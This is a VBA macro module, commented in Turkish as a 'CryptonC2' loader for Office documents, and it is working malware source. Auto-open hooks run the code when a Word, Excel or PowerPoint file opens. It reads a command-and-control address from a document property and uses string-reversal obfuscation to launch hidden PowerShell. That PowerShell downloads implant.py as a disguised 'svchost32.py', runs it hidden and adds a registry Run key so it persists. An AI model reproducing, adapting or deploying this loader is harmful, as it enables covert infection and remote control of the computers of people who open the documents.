Attribute VB_Name = "CryptonMod"
Option Explicit

' =====================================================
'  CryptonC2 - Makro Yukleyici (Word / Excel / PowerPoint)
'  Dokumanin "CryptonC2" ozel ozelliginden C2 adresini okur,
'  gizli PowerShell ile implant.py'yi indirir ve kalici yapar.
' =====================================================

Private ranFlag As Boolean

Private Function GetC2() As String
    On Error Resume Next
    Dim v As Variant
    v = ""
    v = ActiveDocument.CustomDocumentProperties("CryptonC2").Value
    If Err.Number <> 0 Then Err.Clear
    If Len(v) = 0 Then v = ThisWorkbook.CustomDocumentProperties("CryptonC2").Value
    If Err.Number <> 0 Then Err.Clear
    If Len(v) = 0 Then v = ActivePresentation.CustomDocumentProperties("CryptonC2").Value
    If Err.Number <> 0 Then Err.Clear
    GetC2 = CStr(v)
End Function

Public Sub AutoOpen()
    CryptonRun
End Sub

Public Sub Workbook_Open()
    CryptonRun
End Sub

Public Sub Auto_Open()
    CryptonRun
End Sub

Public Sub OnSlideShowPageChange(ByVal Wn As Long)
    CryptonRun
End Sub

Public Sub CryptonRun()
    If ranFlag Then Exit Sub
    ranFlag = True
    On Error Resume Next
    Dim u As String
    u = GetC2()
    If Len(u) = 0 Then Exit Sub
    Dim sh As Object
    Set sh = CreateObject(StrReverse("llehS.tpircW"))
    sh.Run BuildCmd(u), 0, False
End Sub

Private Function BuildCmd(u As String) As String
    Dim q As String
    q = Chr(34)
    Dim ps As String
    ps = "$f=$env:appdata+'\svchost32.py';" & _
         "(New-Object Net.WebClient).DownloadFile('" & u & "/implant.py',$f);" & _
         "$py=(Get-Command pythonw,python,py -ErrorAction SilentlyContinue|Select-Object -First 1).Source;" & _
         "if($py){Start-Process $py ([char]34+$f+[char]34) -WindowStyle Hidden};" & _
         "Set-ItemProperty -Path 'HKCU:\Software\Microsoft\Windows\CurrentVersion\Run' -Name 'CryptonSvc' -Value ($py+' '+[char]34+$f+[char]34)"
    BuildCmd = StrReverse("llehsrewop") & " -w " & StrReverse("neddih") & " -nop -c " & q & ps & q
End Function
